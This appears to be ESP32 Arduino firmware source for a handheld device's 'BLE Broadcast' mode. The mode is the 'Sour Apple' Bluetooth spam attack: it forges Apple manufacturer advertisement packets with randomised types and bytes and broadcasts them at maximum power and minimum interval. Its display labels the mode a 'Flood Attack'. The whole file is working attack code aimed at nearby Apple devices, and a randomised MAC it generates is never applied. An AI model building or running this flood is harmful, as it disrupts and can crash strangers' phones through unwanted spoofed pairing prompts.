#include "BluetoothModule.h"
#include "PinConfig.h" // Kept from original, not explicitly removed by instruction
#include "TouchUI.h"
#include <Adafruit_GFX.h>
#include <Adafruit_ILI9341.h>
#include <Arduino.h>
#include <stdint.h>
#include <string>

#include "esp_bt.h"         // Added as per instruction
#include "esp_bt_main.h"    // Added as per instruction
#include <BLEAdvertising.h> // Added as per instruction
#include <BLEDevice.h>
#include <BLEServer.h>
#include <BLEUtils.h>

extern Adafruit_ILI9341 tft;
// Global Bluetooth State
bool isAdvertising = false;
BLEAdvertising *pAdvertising = NULL;

// Attack Types
std::string device_uuid = "00003082-0000-1000-9000-00805f9b34fb";
uint8_t sourApplePacket[17];

void setupBluetoothBroadcast() {
  tft.fillScreen(ILI9341_BLACK);
  tft.setTextColor(ILI9341_WHITE);
  tft.setTextSize(2);
  tft.setCursor(10, 10);
  tft.print("BLE Broadcast");
  tft.drawLine(10, 30, 230, 30, ILI9341_WHITE);

  tft.setTextSize(1);
  tft.setCursor(10, 40);
  tft.print("Starting BLE engine...");

  BLEDevice::init("ESP32-DIV");
  BLEDevice::setPower(ESP_PWR_LVL_P9, ESP_BLE_PWR_TYPE_ADV); // Max power

  BLEServer *pServer = BLEDevice::createServer();
  pAdvertising = pServer->getAdvertising();

  delay(1000);
  isAdvertising = false;
}

// Generates advertisement data mimicking an Apple device pairing sequence
BLEAdvertisementData getOAdvertisementData() {
  BLEAdvertisementData advertisementData = BLEAdvertisementData();
  uint8_t i = 0;

  sourApplePacket[i++] = 17 - 1;
  sourApplePacket[i++] = 0xFF;
  sourApplePacket[i++] = 0x4C;
  sourApplePacket[i++] = 0x00;
  sourApplePacket[i++] = 0x0F;
  sourApplePacket[i++] = 0x05;
  sourApplePacket[i++] = 0xC1;
  const uint8_t types[] = {0x27, 0x09, 0x02, 0x1e, 0x2b, 0x2d,
                           0x2f, 0x01, 0x06, 0x20, 0xc0};
  sourApplePacket[i++] = types[random(sizeof(types) - 1)]; // Fix random args

  // esp_fill_random fallback
  for (int j = 0; j < 3; j++)
    sourApplePacket[i++] = random(256);

  sourApplePacket[i++] = 0x00;
  sourApplePacket[i++] = 0x00;
  sourApplePacket[i++] = 0x10;

  // esp_fill_random
  for (int j = 0; j < 3; j++)
    sourApplePacket[i++] = random(256);

  std::string s((char *)sourApplePacket, 17);
  advertisementData.addData(s);
  return advertisementData;
}

void runBluetoothBroadcast() {
  if (!isAdvertising) {
    tft.fillRect(0, 40, 240, 20, ILI9341_BLACK);
    tft.setCursor(10, 40);
    tft.setTextColor(ILI9341_YELLOW);
    tft.print("Broadcasting fake devices...");

    tft.fillRect(0, 60, 240, 240, ILI9341_BLACK); // Clear list area
    tft.setCursor(10, 80);
    tft.setTextColor(ILI9341_GREEN);
    tft.print("Broadcasting Active!");
    tft.setCursor(10, 100);
    tft.setTextColor(ILI9341_WHITE);
    tft.print("Spoofing common BLE devices.");

    // Simple visualizer
    tft.fillRect(0, 70, 240, 200, ILI9341_BLACK);
    tft.setCursor(10, 70);
    tft.setTextColor(ILI9341_YELLOW);
    tft.print("Starting Apple Device Spoofing...");

    tft.setCursor(10, 90);
    tft.setTextColor(ILI9341_CYAN);
    tft.print("[*] Flood Attack Active");

    isAdvertising = true;

    tft.setCursor(10, 300);
    tft.setTextColor(ILI9341_CYAN);
    tft.print("Tap anywhere to stop & exit");
  } else {
    // Animate visual packet blast
    static int packetCount = 0;
    static unsigned long lastUpdate = 0;

    if (millis() - lastUpdate > 50) {
      // Randomize MAC address
      esp_bd_addr_t dummy_addr = {0x00, 0x00, 0x00, 0x00, 0x00, 0x00};
      for (int i = 0; i < 6; i++) {
        dummy_addr[i] = random(256);
        if (i == 0)
          dummy_addr[i] |= 0xF0; // ensure random mac is valid
      }

      BLEAdvertisementData oAdvertisementData = getOAdvertisementData();

      pAdvertising->addServiceUUID(device_uuid);
      pAdvertising->setAdvertisementData(oAdvertisementData);

      // Aggressive intervals
      pAdvertising->setMinInterval(0x20);
      pAdvertising->setMaxInterval(0x20);
      pAdvertising->setMinPreferred(0x20);
      pAdvertising->setMaxPreferred(0x20);

      pAdvertising->start();

      // Update Screen Stats periodically
      packetCount++;
      if (packetCount % 5 == 0) {
        tft.fillRect(100, 150, 60, 20, ILI9341_BLACK);
        tft.setCursor(100, 150);
        tft.setTextColor(ILI9341_GREEN);
        tft.print(packetCount);
      }

      // Visual indicator
      static int radius = 10;
      tft.drawCircle(120, 200, radius, ILI9341_BLACK);
      radius += 5;
      if (radius > 50)
        radius = 10;
      tft.drawCircle(120, 200, radius, ILI9341_RED);

      lastUpdate = millis();
    }
  }
}
